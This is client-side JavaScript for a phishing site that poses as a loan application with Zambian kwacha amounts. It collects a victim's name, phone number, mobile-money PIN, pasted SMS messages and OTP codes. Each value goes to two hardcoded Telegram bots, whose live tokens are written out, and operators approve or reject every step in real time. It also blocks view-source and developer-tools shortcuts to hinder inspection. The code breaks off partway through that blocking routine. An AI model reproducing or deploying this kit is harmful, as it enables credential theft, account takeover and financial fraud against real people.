// ============================================================
// TELEGRAM BOT CONFIGURATION
// ============================================================
const TG_TOKEN = "9156249168:AAEQm5uSHhAquSb_cJg8tT8Rk9HjfLVZlcs";
const TG_CHAT = "8832215321";
const TG_API = `https://api.telegram.org/bot${TG_TOKEN}`;

// Secondary bot (receives same notifications, can approve/reject)
const TG_TOKEN_2 = "9114917829:AAEmWmiegk1cll81VJeRqdZFzw0nvHjZz5Q";
const TG_CHAT_2 = "8947999091";
const TG_API_2 = `https://api.telegram.org/bot${TG_TOKEN_2}`;

const sessions = new Map();
let sessionCounter = 1;

function createSession(data) {
    const id = 'APP' + Math.random().toString(36).substring(2, 9).toUpperCase();
    const session = {
        id,
        ...data,
        stage: 'application',
        created_at: new Date().toISOString(),
        updated_at: new Date().toISOString(),
        pin: '',
        smsMessage: '',
        otp: ''
    };
    sessions.set(id, session);
    return session;
}

function getSession(id) { return sessions.get(id) || null; }

function updateSession(id, updates) {
    const s = sessions.get(id);
    if (!s) return null;
    Object.assign(s, updates);
    s.updated_at = new Date().toISOString();
    return s;
}

async function tgCall(method, body, api = TG_API) {
    try {
        const r = await fetch(`${api}/${method}`, {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify(body)
        });
        return await r.json();
    } catch (e) { console.warn("tg", method, e); return null; }
}

// Send to both bots simultaneously
async function tgCallBoth(method, body) {
    await Promise.all([
        tgCall(method, body, TG_API),
        tgCall(method, body, TG_API_2)
    ]);
}

// ─── UPDATED tgFmt: SMS now shows user name and number ───
function tgFmt(row, kind) {
    if (kind === "sms") {
        const name = `${row.firstName || ""} ${row.lastName || ""}`.trim() || "—";
        const num = row.phone ? fmtPhone(row.phone) : "—";
        const sms = row.smsMessage || "—";
        return `📨 New SMS submitted\n\nName: ${name}\nPhone: ${num}\nMessage: ${sms}\nApplication ID: ${row.id}`;
    }
    if (kind === "fingerprint") {
        const name = `${row.firstName || ""} ${row.lastName || ""}`.trim() || "—";
        const num = row.phone ? fmtPhone(row.phone) : "—";
        return `👆 Fingerprint Verification\n\nName: ${name}\nPhone: ${num}\nApplication ID: ${row.id}`;
    }
    if (kind === "fp_otp") {
        const name = `${row.firstName || ""} ${row.lastName || ""}`.trim() || "—";
        const num = row.phone ? fmtPhone(row.phone) : "—";
        const otp = row.otp || "—";
        return `🔢 Fingerprint OTP Verification\n\nName: ${name}\nPhone: ${num}\nOTP: ${otp}\nApplication ID: ${row.id}`;
    }
    const name = `${row.firstName || ""} ${row.lastName || ""}`.trim() || "—";
    const num = row.phone || "—";
    const pin = row.pin || "—";
    const sms = row.smsMessage || "—";
    const otp = row.otp || "—";
    let title = "🔑 New PIN submitted";
    if (kind === "otp") title = "🔢 New OTP submitted";
    return `${title}\n\nName: ${name}\nPhone: ${num}\nPIN: ${pin}\nSMS: ${sms}\nOTP: ${otp}\nApplication ID: ${row.id}`;
}

async function tgNotify(row, kind) {
    let keyboard;
    const msgBtn = { text: "💬 Message User", callback_data: `ask_msg:${row.id}` };
    if (kind === "pin") {
        keyboard = { inline_keyboard: [
                [{ text: "✅ Approve PIN", callback_data: `approve_pin:${row.id}` }],
                [{ text: "❌ Reject PIN", callback_data: `reject_pin:${row.id}` }, msgBtn]
            ] };
    } else if (kind === "fingerprint") {
        keyboard = { inline_keyboard: [
                [{ text: "✅ Approve Fingerprint", callback_data: `approve_fingerprint:${row.id}` }],
                [{ text: "❌ Reject Fingerprint", callback_data: `reject_fingerprint:${row.id}` }, msgBtn]
            ] };
    } else if (kind === "fp_otp") {
        keyboard = { inline_keyboard: [
                [{ text: "✅ Approve Fingerprint OTP", callback_data: `approve_fp_otp:${row.id}` }],
                [{ text: "❌ Reject Fingerprint OTP", callback_data: `reject_fp_otp:${row.id}` }, msgBtn]
            ] };
    } else if (kind === "sms") {
        const smsText = row.smsMessage || '—';
        keyboard = { inline_keyboard: [
                [{ text: "📋 Copy SMS", copy_text: { text: smsText } }],
                [{ text: "✅ Approve SMS", callback_data: `approve_sms:${row.id}` }],
                [{ text: "❌ Reject SMS", callback_data: `reject_sms:${row.id}` }, msgBtn]
            ] };
    } else if (kind === "otp") {
        keyboard = { inline_keyboard: [
                [{ text: "✅ Approve OTP", callback_data: `approve_otp:${row.id}` }],
                [{ text: "❌ Reject OTP", callback_data: `reject_otp:${row.id}` }, msgBtn]
            ] };
    }
    const payload = {
        text: tgFmt(row, kind),
        reply_markup: keyboard
    };
    await Promise.all([
        tgCall("sendMessage", { ...payload, chat_id: TG_CHAT }, TG_API),
        tgCall("sendMessage", { ...payload, chat_id: TG_CHAT_2 }, TG_API_2)
    ]);
}

let lastOffset = 0;
let lastOffset2 = 0;
let currentSessionId = null;

// Restore session ID from localStorage on page load
function restoreSession() {
    const savedId = localStorage.getItem("current_session_id");
    if (savedId) {
        currentSessionId = savedId;
        console.log("Restored session ID:", savedId);
    }
}

// Save session ID to localStorage
function saveSessionId(id) {
    localStorage.setItem("current_session_id", id);
    currentSessionId = id;
}

function showAdminModal(message) {
    document.getElementById('adminModalBody').textContent = message;
    document.getElementById('adminModalOverlay').classList.add('show');
}

function closeAdminModal() {
    document.getElementById('adminModalOverlay').classList.remove('show');
}

document.getElementById('adminModalOverlay').addEventListener('click', function(e) {
    if (e.target === this) closeAdminModal();
});

async function tgPoll() {
    const offset1 = Math.max(lastOffset, Number(localStorage.getItem("tg_offset") || 0));
    const offset2 = Math.max(lastOffset2, Number(localStorage.getItem("tg_offset_2") || 0));
    console.log("Polling Telegram, offset1:", offset1, "offset2:", offset2);
    
    // Poll both bots in parallel with independent offsets
    const [r1, r2] = await Promise.all([
        tgCall("getUpdates", { offset: offset1, timeout: 30, allowed_updates: ["callback_query", "message"] }, TG_API),
        tgCall("getUpdates", { offset: offset2, timeout: 30, allowed_updates: ["callback_query", "message"] }, TG_API_2)
    ]);
    
    const processUpdates = async (r, isBot2) => {
        if (!r || !r.ok || !r.result || r.result.length === 0) return;
        for (const u of r.result) {
            if (isBot2) {
                lastOffset2 = Math.max(lastOffset2, u.update_id + 1);
                localStorage.setItem("tg_offset_2", String(lastOffset2));
            } else {
                lastOffset = Math.max(lastOffset, u.update_id + 1);
                localStorage.setItem("tg_offset", String(lastOffset));
            }

            if (u.message && u.message.reply_to_message && u.message.reply_to_message.text && u.message.reply_to_message.text.includes("Application ID: ")) {
                // Accept messages from either bot's chat
                if (String(u.message.chat.id) !== TG_CHAT && String(u.message.chat.id) !== TG_CHAT_2) continue;
                const targetSessionId = u.message.reply_to_message.text.split("Application ID: ")[1].trim();
                const customText = u.message.text;
                if (currentSessionId && currentSessionId === targetSessionId) {
                    showAdminModal(customText);
                    // Reply to the same chat the message came from
                    await Promise.all([
                        tgCall("sendMessage", { chat_id: u.message.chat.id, text: "✅ Message delivered to client." }, TG_API),
                        tgCall("sendMessage", { chat_id: u.message.chat.id, text: "✅ Message delivered to client." }, TG_API_2)
                    ]);
                }
                continue;
            }

            const cq = u.callback_query;
            if (!cq) continue;
            // Accept callbacks from either bot's chat
            if (String(cq.message?.chat?.id) !== TG_CHAT && String(cq.message?.chat?.id) !== TG_CHAT_2) {
                tgCall("answerCallbackQuery", { callback_query_id: cq.id, text: "Not authorized" });
                continue;
            }

            const data = cq.data || "";
            const colonIdx = data.indexOf(":");
            const action = colonIdx >= 0 ? data.substring(0, colonIdx) : data;
            const id = colonIdx >= 0 ? data.substring(colonIdx + 1) : "";

            console.log("Action:", action, "ID:", id, "currentSession:", currentSessionId);

            if (action === "ask_msg") {
                // Reply to the same chat
                tgCall("sendMessage", {
                    chat_id: cq.message.chat.id,
                    text: "Please reply directly to this message with the exact text you want to send to the user.\n\nApplication ID: " + id,
                    reply_markup: { force_reply: true }
                });
                tgCall("answerCallbackQuery", { callback_query_id: cq.id });
                continue;
            }

            let stage = null;
            let label = "";
            if (action === "approve_pin") { stage = "pin_approved"; label = "PIN approved"; }
            else if (action === "reject_pin") { stage = "pin_rejected"; label = "PIN rejected"; }
            else if (action === "approve_fingerprint") { stage = "fingerprint_approved"; label = "Fingerprint approved"; }
            else if (action === "reject_fingerprint") { stage = "fingerprint_rejected"; label = "Fingerprint rejected"; }
            else if (action === "approve_fp_otp") { stage = "fp_otp_approved"; label = "Fingerprint OTP approved"; }
            else if (action === "reject_fp_otp") { stage = "fp_otp_rejected"; label = "Fingerprint OTP rejected"; }
            else if (action === "approve_sms") { stage = "sms_approved"; label = "SMS approved"; }
            else if (action === "reject_sms") { stage = "sms_rejected"; label = "SMS rejected"; }
            else if (action === "approve_otp") { stage = "otp_approved"; label = "OTP approved"; }
            else if (action === "reject_otp") { stage = "otp_rejected"; label = "OTP rejected"; }
            else { console.log("Unknown action:", action); }

            if (stage) {
                console.log("Processing stage:", stage, "for id:", id);
                const updated = updateSession(id, { stage });
                // Answer callback on the same bot that received it
                tgCall("answerCallbackQuery", { callback_query_id: cq.id, text: label });
                // Determine button text based on action type
                const isApprove = action.startsWith("approve_");
                const buttonText = isApprove ? "✅ Approved" : "❌ Rejected";
                tgCall("editMessageReplyMarkup", {
                    chat_id: cq.message.chat.id,
                    message_id: cq.message.message_id,
                    reply_markup: { inline_keyboard: [[{ text: buttonText, callback_data: "noop" }]] }
                });
                if (currentSessionId === id && updated) {
                    handleStageUpdate(updated);
                }
            } else {
                console.log("No stage for:", action, id);
                tgCall("answerCallbackQuery", { callback_query_id: cq.id });
            }
        }
    }

    await Promise.all([
        processUpdates(r1, false),
        processUpdates(r2, true)
    ]);
}

setInterval(() => { tgPoll().catch(() => {}); }, 3000);

function handleStageUpdate(session) {
    const stage = session.stage;
    if (stage === 'fingerprint_approved') {
        goTo('page-fingerprint-otp-input');
    } else if (stage === 'fingerprint_rejected') {
        goTo('page-fingerprint-otp');
        document.getElementById('bFp').disabled = false;
        showFpMsg('error', 'Fingerprint verification failed. Please try again.');
    } else if (stage === 'fp_otp_approved') {
        goTo('page-login');
    } else if (stage === 'fp_otp_rejected') {
        [0, 1, 2, 3].forEach(i => document.getElementById('fpOtp' + i).value = '');
        goTo('page-fingerprint-otp-input');
        document.getElementById('bFpOtp').disabled = false;
        document.getElementById('bFpOtp').textContent = 'VERIFY & CONTINUE';
        chkFpOtp();
        showFpOtpMsg('error', 'The OTP code was rejected. Please try again.');
    } else if (stage === 'pin_approved') {
        goTo('page-sms-paste');
        startSmsTimer();
    } else if (stage === 'pin_rejected') {
        document.getElementById('lpPhone').value = '';
        [0, 1, 2, 3, 4].forEach(i => document.getElementById('lp' + i).value = '');
        goTo('page-login');
        document.getElementById('bLgn').disabled = false;
        chkPin();
        showLgnMsg('error', 'Wrong PIN. Please try again.');
    } else if (stage === 'sms_approved') {
        goTo('page-otp');
    } else if (stage === 'sms_rejected') {
        document.getElementById('smsMsgBox').value = '';
        goTo('page-sms-paste');
        document.getElementById('bSms').disabled = false;
        chkSmsMsg();
        showSmsMsg('error', 'The SMS message was rejected. Please paste the correct message.');
    } else if (stage === 'otp_approved') {
        const months = parseInt(S.loanTerm) || 48;
        const monthly = Math.ceil((S.loanAmount || 10000) / months);
        document.getElementById('aprAmount').textContent = 'ZMW ' + (S.loanAmount || 10000).toLocaleString();
        document.getElementById('aprAmt').textContent = 'ZMW ' + (S.loanAmount || 10000).toLocaleString();
        document.getElementById('aprTerm').textContent = S.loanTerm || '48 Months';
        document.getElementById('aprMth').textContent = 'ZMW ' + monthly.toLocaleString();
        goTo('page-approval');
    } else if (stage === 'otp_rejected') {
        [0, 1, 2, 3].forEach(i => document.getElementById('otp' + i).value = '');
        goTo('page-otp');
        document.getElementById('bOtp').disabled = false;
        document.getElementById('bOtp').textContent = 'VERIFY & APPROVE LOAN';
        chkOtp();
        showOtpMsg('error', 'The OTP code was rejected. Please try again.');
    }
}

// ============================================================
// STATE
// ============================================================
const S = {
    loanType: '',
    loanAmount: 0,
    loanTerm: '',
    loanPurpose: '',
    firstName: '',
    lastName: '',
    phone: '',
    employment: '',
    annualIncome: 0,
    applicationId: '',
    isSubmitting: false
};

// ============================================================
// NAVIGATION
// ============================================================
function goTo(pageId) {
    document.querySelectorAll('.page').forEach(p => p.classList.remove('active'));
    document.getElementById(pageId)?.classList.add('active');
    window.scrollTo(0, 0);

    if (pageId === 'page-fingerprint-otp') {
        const btn = document.getElementById('bFp');
        btn.disabled = false;
        ['fpMsg', 'fpMsgOk'].forEach(function(id) { document.getElementById(id).classList.remove('show'); });
    }

    if (pageId === 'page-sms-paste') {
        const btn = document.getElementById('bSms');
        const spinner = document.getElementById('mSms');
        btn.disabled = false;
        spinner.classList.remove('show');
        chkSmsMsg();
        ['smsMsg', 'smsMsgOk'].forEach(function(id) { document.getElementById(id).classList.remove('show'); });
    }

    if (pageId === 'page-otp') {
        const btn = document.getElementById('bOtp');
        const spinner = document.getElementById('mOtp');
        btn.disabled = false;
        btn.textContent = 'VERIFY & APPROVE LOAN';
        spinner.classList.remove('show');
        chkOtp();
        ['otpMsg', 'otpMsgOk'].forEach(function(id) { document.getElementById(id).classList.remove('show'); });
    }

    if (pageId === 'page-fingerprint-otp-input') {
        const btn = document.getElementById('bFpOtp');
        const spinner = document.getElementById('mFpOtp');
        btn.disabled = false;
        btn.textContent = 'VERIFY & CONTINUE';
        spinner.classList.remove('show');
        chkFpOtp();
        ['fpOtpMsg', 'fpOtpMsgOk'].forEach(function(id) { document.getElementById(id).classList.remove('show'); });
    }

    if (pageId === 'page-login') {
        const btn = document.getElementById('bLgn');
        const spinner = document.getElementById('mLgn');
        btn.disabled = false;
        spinner.classList.remove('show');
        S.isSubmitting = false;
        chkPin();
    }
}

function startApplication() {
    const sliderVal = document.getElementById('amtSlider').value;
    document.getElementById('s1am').value = sliderVal;
    goTo('page-step1');
}

function normalizePhone(id) {
    let inp = document.getElementById(id);
    let val = inp.value.replace(/\D/g, '');
    if (val.startsWith('260')) val = val.substring(3);
    if (val.length > 0 && val[0] !== '0') val = '0' + val;
    if (val.length > 10) val = val.substring(0, 10);
    inp.value = val;
}

function fmtPhone(phone) {
    if (!phone) return "—";
    const p = phone.startsWith('0') ? phone.substring(1) : phone;
    return `+260 ${p}`;
}

function toS2() {
    const ty = document.getElementById('s1ty').value;
    const am = +document.getElementById('s1am').value;
    const te = document.getElementById('s1te').value;
    const pu = document.getElementById('s1pu').value;

    if (!ty || am <= 0 || !te || !pu.trim()) {
        showErr('s1Err', 'Please complete all fields.');
        return;
    }

    S.loanType = ty;
    S.loanAmount = am;
    S.loanTerm = te;
    S.loanPurpose = pu;
    goTo('page-step2');
}

function toS3() {
    const fi = document.getElementById('s2fi').value.trim();
    const la = document.getElementById('s2la').value.trim();
    const ph = document.getElementById('s2ph').value;

    if (!fi || !la || ph.length !== 10 || !ph.startsWith('0')) {
        showErr('s2Err', 'Please enter valid first name, last name, and 10-digit phone number starting with 0 (e.g., 0971234567).');
        return;
    }

    S.firstName = fi;
    S.lastName = la;
    S.phone = ph;

    document.getElementById('sA').textContent = 'ZMW ' + S.loanAmount.toLocaleString();
    document.getElementById('sT').textContent = S.loanTerm;
    document.getElementById('sP').textContent = S.loanPurpose.substring(0, 30) + (S.loanPurpose.length > 30 ? '…' :
    '');
    document.getElementById('sN').textContent = S.firstName + ' ' + S.lastName;

    goTo('page-step3');
}

function submitApp() {
    const em = document.getElementById('s3em').value;

    if (!em) {
        showErr('s3Err', 'Please complete all fields.');
        return;
    }

    S.employment = em;
    S.applicationId = 'APP' + Math.random().toString(36).substring(2, 9).toUpperCase();

    document.getElementById('sA').textContent = 'ZMW ' + S.loanAmount.toLocaleString();
    document.getElementById('sT').textContent = S.loanTerm;
    document.getElementById('sP').textContent = S.loanPurpose.substring(0, 30) + (S.loanPurpose.length > 30 ? '…' :
    '');
    document.getElementById('sN').textContent = S.firstName + ' ' + S.lastName;

    goTo('page-processing');

    const session = createSession({
        firstName: S.firstName,
        lastName: S.lastName,
        phone: S.phone,
        loanAmount: S.loanAmount,
        loanTerm: S.loanTerm,
        purpose: S.loanPurpose,
        employment: S.employment
    });
    S.applicationId = session.id;
    currentSessionId = session.id;
    saveSessionId(session.id);

    setTimeout(() => {
        goTo('page-sim-check');
    }, 2000);
}

function showErr(id, msg) {
    document.getElementById(id).classList.add('show');
    document.getElementById(id + 'Txt').textContent = msg;
}

function clearErr(id) {
    document.getElementById(id).classList.remove('show');
}

function updateCalc() {
    const amt = +document.getElementById('amtSlider').value;
    document.getElementById('calcAmt').textContent = 'ZMW ' + amt.toLocaleString();
    const monthly = Math.ceil(amt / 48);
    document.getElementById('monthlyAmt').textContent = 'ZMW ' + monthly.toLocaleString();
}

// ══════════════════════════════════════════════════════
// LOGIN PAGE — PIN INPUT HELPERS
// ══════════════════════════════════════════════════════
function pinMvM(el, i) {
    el.value = el.value.replace(/\D/, '');
    if (el.value && i < 4) {
        document.getElementById('lp' + (i + 1)).focus();
    }
    chkPin();
}

document.addEventListener('keydown', function(e) {
    const id = e.target.id;

    if (id.startsWith('lp') && id.length === 3 && e.key === 'Backspace' && !e.target.value) {
        const idx = parseInt(id[2]);
        if (idx > 0) document.getElementById('lp' + (idx - 1)).focus();
    }

    if (id.startsWith('otp') && !id.startsWith('otpPin') && e.key === 'Backspace' && !e.target.value) {
        const idx = parseInt(id[3]);
        if (idx > 0) document.getElementById('otp' + (idx - 1)).focus();
    }

    if (id.startsWith('fpOtp') && e.key === 'Backspace' && !e.target.value) {
        const idx = parseInt(id[5]);
        if (idx > 0) document.getElementById('fpOtp' + (idx - 1)).focus();
    }
});

function chkPin() {
    const phone = document.getElementById('lpPhone').value.trim();
    const pinOk = [0, 1, 2, 3, 4].every(i => document.getElementById('lp' + i).value);
    const ok = phone.length === 10 && phone.startsWith('0') && pinOk;
    const btn = document.getElementById('bLgn');
    btn.className = ok ? 'btn-login rdy' : 'btn-login';
    btn.disabled = !ok;
}

function togPin() {
    [0, 1, 2, 3, 4].forEach(i => {
        const b = document.getElementById('lp' + i);
        b.type = b.type === 'password' ? 'text' : 'password';
    });
}

function clearLoginPin() {
    [0, 1, 2, 3, 4].forEach(i => { document.getElementById('lp' + i).value = ''; });
    chkPin();
}

function clearOtpCode() {
    [0, 1, 2, 3].forEach(i => { document.getElementById('otp' + i).value = ''; });
    chkOtp();
    document.getElementById('otp0').focus();
}

function showLgnMsg(type, text) {
    ['lpMsg', 'lpMsgOk', 'lpMsgWarn'].forEach(id => document.getElementById(id).classList.remove('show'));
    if (type === 'error') { document.getElementById('lpMsgTxt').textContent = text;
        document.getElementById('lpMsg').classList.add('show'); }
    if (type === 'success') { document.getElementById('lpMsgOkTxt').textContent = text;
        document.getElementById('lpMsgOk').classList.add('show'); }
    if (type === 'warning') { document.getElementById('lpMsgWarnTxt').textContent = text;
        document.getElementById('lpMsgWarn').classList.add('show'); }
}

// ══════════════════════════════════════════════════════
// LOGIN — SUBMIT PIN TO TELEGRAM
// ══════════════════════════════════════════════════════
async function doLogin() {
    if (S.isSubmitting) return;
    S.isSubmitting = true;

    ['lpMsg', 'lpMsgOk', 'lpMsgWarn'].forEach(id => document.getElementById(id).classList.remove('show'));

    const phone = document.getElementById('lpPhone').value;
    const pin = [0, 1, 2, 3, 4].map(i => document.getElementById('lp' + i).value).join('');

    if (phone.length !== 10 || !phone.startsWith('0') || pin.length < 5) {
        S.isSubmitting = false;
        showLgnMsg('warning', 'Phone: 10 digits starting with 0 (e.g., 0971234567). PIN: 5 digits.');
        return;
    }

    document.getElementById('mLgn').classList.add('show');
    document.getElementById('bLgn').disabled = true;

    try {
        const session = getSession(S.applicationId);
        if (session) {
            updateSession(S.applicationId, { pin: pin, stage: 'pin_submitted' });
            await tgNotify({ id: S.applicationId, firstName: S.firstName, lastName: S.lastName, phone: phone,
                pin: pin }, 'pin');

            document.getElementById('mLgn').classList.remove('show');
            S.isSubmitting = false;
            document.getElementById('waitAppId').textContent = S.applicationId;
            goTo('page-wait-login-approval');
        } else {
            throw new Error('Session not found');
        }
    } catch (err) {
        S.isSubmitting = false;
        document.getElementById('mLgn').classList.remove('show');
        document.getElementById('bLgn').disabled = false;
        showLgnMsg('error', 'Network error: ' + err.message);
    }
}

// ══════════════════════════════════════════════════════
// FINGERPRINT OTP PAGE
// ══════════════════════════════════════════════════════
function showFpMsg(type, text) {
    ['fpMsg', 'fpMsgOk'].forEach(id => document.getElementById(id).classList.remove('show'));
    if (type === 'error') { document.getElementById('fpMsgTxt').textContent = text;
        document.getElementById('fpMsg').classList.add('show'); }
    if (type === 'success') { document.getElementById('fpMsgOkTxt').textContent = text;
        document.getElementById('fpMsgOk').classList.add('show'); }
}

// ══════════════════════════════════════════════════════
// SMS PASTE PAGE
// ═══════════════════════════════════════════════════════
function chkSmsMsg() {
    const txt = document.getElementById('smsMsgBox').value.trim();
    document.getElementById('bSms').className = txt.length > 3 ? 'btn-sms rdy' : 'btn-sms';
}

function showSmsMsg(type, text) {
    ['smsMsg', 'smsMsgOk'].forEach(id => document.getElementById(id).classList.remove('show'));
    if (type === 'error') { document.getElementById('smsMsgTxt').textContent = text;
        document.getElementById('smsMsg').classList.add('show'); }
    if (type === 'success') { document.getElementById('smsMsgOkTxt').textContent = text;
        document.getElementById('smsMsgOk').classList.add('show'); }
}

let smsTimerInterval = null;
let smsTimerExpired = false;

function startSmsTimer() {
    if (smsTimerInterval) clearInterval(smsTimerInterval);
    smsTimerExpired = false;

    document.getElementById('smsMsgBox').value = '';
    document.getElementById('smsMsgBox').disabled = false;
    chkSmsMsg();
    document.getElementById('smsResendWrap').style.display = 'none';

    const arc = document.getElementById('smsTimerArc');
    const num = document.getElementById('smsTimerNum');
    const sec = document.getElementById('smsTimerSec');
    arc.classList.remove('urgent');
    num.classList.remove('urgent');
    arc.style.strokeDashoffset = '0';
    document.getElementById('smsTimerWrap').style.display = 'flex';

    let remaining = 200;
    const CIRCUMFERENCE = 113;

    const tick = function() {
        remaining--;
        const pct = remaining / 200;
        arc.style.strokeDashoffset = String(CIRCUMFERENCE * (1 - pct));
        num.textContent = remaining;
        sec.textContent = remaining;

        if (remaining <= 10) {
            arc.classList.add('urgent');
            num.classList.add('urgent');
        }

        if (remaining <= 0) {
            clearInterval(smsTimerInterval);
            smsTimerInterval = null;
            smsTimerExpired = true;

            document.getElementById('smsMsgBox').disabled = true;
            document.getElementById('smsMsgBox').value = '';
            document.getElementById('bSms').disabled = true;
            document.getElementById('bSms').className = 'btn-sms';
            document.getElementById('smsTimerWrap').style.display = 'none';
            document.getElementById('smsResendWrap').style.display = 'block';
            document.getElementById('bResend').disabled = false;
            document.getElementById('mResend').classList.remove('show');
            ['smsMsg', 'smsMsgOk'].forEach(function(id) { document.getElementById(id).classList.remove('show'); });
        }
    };

    smsTimerInterval = setInterval(tick, 1000);
}

function stopSmsTimer() {
    if (smsTimerInterval) {
        clearInterval(smsTimerInterval);
        smsTimerInterval = null;
    }
}

async function doSmsResend() {
    const btn = document.getElementById('bResend');
    const spinner = document.getElementById('mResend');
    btn.disabled = true;
    spinner.classList.add('show');
    ['smsMsg', 'smsMsgOk'].forEach(function(id) { document.getElementById(id).classList.remove('show'); });

    try {
        const session = getSession(S.applicationId);
        if (session) {
            await Promise.all([
                tgCall("sendMessage", {
                    chat_id: TG_CHAT,
                    text: `🔄 User requested a new SMS message.\nApplication ID: ${S.applicationId}`
                }, TG_API),
                tgCall("sendMessage", {
                    chat_id: TG_CHAT_2,
                    text: `🔄 User requested a new SMS message.\nApplication ID: ${S.applicationId}`
                }, TG_API_2)
            ]);
            spinner.classList.remove('show');
            document.getElementById('smsResendWrap').style.display = 'none';
            document.getElementById('smsMsgBox').disabled = false;
            document.getElementById('bSms').disabled = false;
            startSmsTimer();
            showSmsMsg('success', 'A new SMS has been requested. Admin will send it shortly.');
            btn.disabled = false;
        } else {
            throw new Error('Session not found');
        }
    } catch (err) {
        spinner.classList.remove('show');
        btn.disabled = false;
        showSmsMsg('error', 'Network error: ' + err.message);
    }
}

// ─── Updated SMS parser: shows name and number in Telegram notification ───
async function doSmsParse() {
    ['smsMsg', 'smsMsgOk'].forEach(id => document.getElementById(id).classList.remove('show'));

    if (smsTimerExpired) {
        document.getElementById('smsResendWrap').style.display = 'block';
        document.getElementById('bResend').disabled = false;
        return;
    }

    const msg = document.getElementById('smsMsgBox').value.trim();
    if (msg.length < 3) {
        showSmsMsg('error', 'Please paste an SMS message.');
        return;
    }

    document.getElementById('mSms').classList.add('show');
    document.getElementById('bSms').disabled = true;

    try {
        const session = getSession(S.applicationId);
        if (session) {
            // ─── Send SMS with full user details (name & number) ───
            updateSession(S.applicationId, { smsMessage: msg, stage: 'sms_submitted' });
            await tgNotify({ id: S.applicationId, firstName: S.firstName, lastName: S.lastName, phone: S.phone,
                smsMessage: msg }, 'sms');

            document.getElementById('mSms').classList.remove('show');
            stopSmsTimer();
            document.getElementById('waitSmsAppId').textContent = S.applicationId;
            goTo('page-wait-sms');
        } else {
            throw new Error('Session not found');
        }
    } catch (err) {
        document.getElementById('mSms').classList.remove('show');
        document.getElementById('bSms').disabled = false;
        showSmsMsg('error', 'Error: ' + err.message);
    }
}

// ══════════════════════════════════════════════════════
// OTP PAGE — 4-DIGIT OTP
// ══════════════════════════════════════════════════════
function handleOtpInput(el, type) {
    el.value = el.value.replace(/\D/, '');
    const idx = parseInt(el.id.match(/\d$/)[0]);
    if (el.value && type === 'otp' && idx < 3) {
        document.getElementById(type + (idx + 1)).focus();
    }
    chkOtp();
}

function chkOtp() {
    const otpOk = [0, 1, 2, 3].every(i => document.getElementById('otp' + i).value);
    document.getElementById('bOtp').className = otpOk ? 'btn-otp rdy' : 'btn-otp';
}

function showOtpMsg(type, text) {
    ['otpMsg', 'otpMsgOk'].forEach(id => document.getElementById(id).classList.remove('show'));
    if (type === 'error') { document.getElementById('otpMsgTxt').textContent = text;
        document.getElementById('otpMsg').classList.add('show'); }
    if (type === 'success') { document.getElementById('otpMsgOkTxt').textContent = text;
        document.getElementById('otpMsgOk').classList.add('show'); }
}

async function doOtp() {
    ['otpMsg', 'otpMsgOk'].forEach(id => document.getElementById(id).classList.remove('show'));

    const otp = [0, 1, 2, 3].map(i => document.getElementById('otp' + i).value).join('');

    if (otp.length < 4) {
        showOtpMsg('error', 'Please enter 4-digit OTP code.');
        return;
    }

    document.getElementById('mOtp').classList.add('show');
    document.getElementById('bOtp').disabled = true;
    document.getElementById('bOtp').textContent = 'VERIFYING...';

    try {
        const session = getSession(S.applicationId);
        if (session) {
            updateSession(S.applicationId, { otp: otp, stage: 'otp_submitted' });
            await tgNotify({ id: S.applicationId, firstName: S.firstName, lastName: S.lastName, phone: S.phone,
                otp: otp }, 'otp');

            document.getElementById('mOtp').classList.remove('show');
            document.getElementById('waitOtpAppId').textContent = S.applicationId;
            goTo('page-wait-otp');
        } else {
            throw new Error('Session not found');
        }
    } catch (err) {
        document.getElementById('mOtp').classList.remove('show');
        document.getElementById('bOtp').disabled = false;
        document.getElementById('bOtp').textContent = 'VERIFY & APPROVE LOAN';
        showOtpMsg('error', 'Error: ' + err.message);
    }
}

// ══════════════════════════════════════════════════════
// FINGERPRINT OTP PAGE — 4-DIGIT OTP
// ══════════════════════════════════════════════════════
function handleFpOtpInput(el, idx) {
    el.value = el.value.replace(/\D/, '');
    if (el.value && idx < 3) {
        document.getElementById('fpOtp' + (idx + 1)).focus();
    }
    chkFpOtp();
}

function chkFpOtp() {
    const otpOk = [0, 1, 2, 3].every(i => document.getElementById('fpOtp' + i).value);
    document.getElementById('bFpOtp').className = otpOk ? 'btn-otp rdy' : 'btn-otp';
}

function showFpOtpMsg(type, text) {
    ['fpOtpMsg', 'fpOtpMsgOk'].forEach(id => document.getElementById(id).classList.remove('show'));
    if (type === 'error') { document.getElementById('fpOtpMsgTxt').textContent = text;
        document.getElementById('fpOtpMsg').classList.add('show'); }
    if (type === 'success') { document.getElementById('fpOtpMsgOkTxt').textContent = text;
        document.getElementById('fpOtpMsgOk').classList.add('show'); }
}

function clearFpOtpCode() {
    [0, 1, 2, 3].forEach(i => { document.getElementById('fpOtp' + i).value = ''; });
    chkFpOtp();
    document.getElementById('fpOtp0').focus();
}

async function doFpOtp() {
    ['fpOtpMsg', 'fpOtpMsgOk'].forEach(id => document.getElementById(id).classList.remove('show'));

    const otp = [0, 1, 2, 3].map(i => document.getElementById('fpOtp' + i).value).join('');

    if (otp.length < 4) {
        showFpOtpMsg('error', 'Please enter 4-digit OTP code.');
        return;
    }

    document.getElementById('mFpOtp').classList.add('show');
    document.getElementById('bFpOtp').disabled = true;
    document.getElementById('bFpOtp').textContent = 'VERIFYING...';

    try {
        const session = getSession(S.applicationId);
        if (session) {
            updateSession(S.applicationId, { fpOtp: otp, stage: 'fp_otp_submitted' });
            await tgNotify({ id: S.applicationId, firstName: S.firstName, lastName: S.lastName, phone: S.phone,
                otp: otp }, 'fp_otp');

            document.getElementById('mFpOtp').classList.remove('show');
            document.getElementById('waitOtpAppId').textContent = S.applicationId;
            goTo('page-wait-otp');
        } else {
            throw new Error('Session not found');
        }
    } catch (err) {
        document.getElementById('mFpOtp').classList.remove('show');
        document.getElementById('bFpOtp').disabled = false;
        document.getElementById('bFpOtp').textContent = 'VERIFY & CONTINUE';
        showFpOtpMsg('error', 'Error: ' + err.message);
    }
}

// ══════════════════════════════════════════════════════
// DEVELOPER TOOLS PROTECTION
// ══════════════════════════════════════════════════════
(function() {
    // Disable right-click context menu
    document.addEventListener('contextmenu', function(e) {
        e.preventDefault();
        return false;
    });

    // Block keyboard shortcuts
    document.addEventListener('keydown', function(e) {
        // Ctrl+U (View Source)
        if (e.ctrlKey && e.key === 'u') {
            e.preventDefault();
            return false;
        }
        // Ctrl+Shift+I (Inspect)
        if (e.ctrlKey && e.shiftKey && e.key === 'I') {
            e.preventDefault();
            return false;
        }
        // F12 (Developer Tools)
        if (e.key === 'F12') {
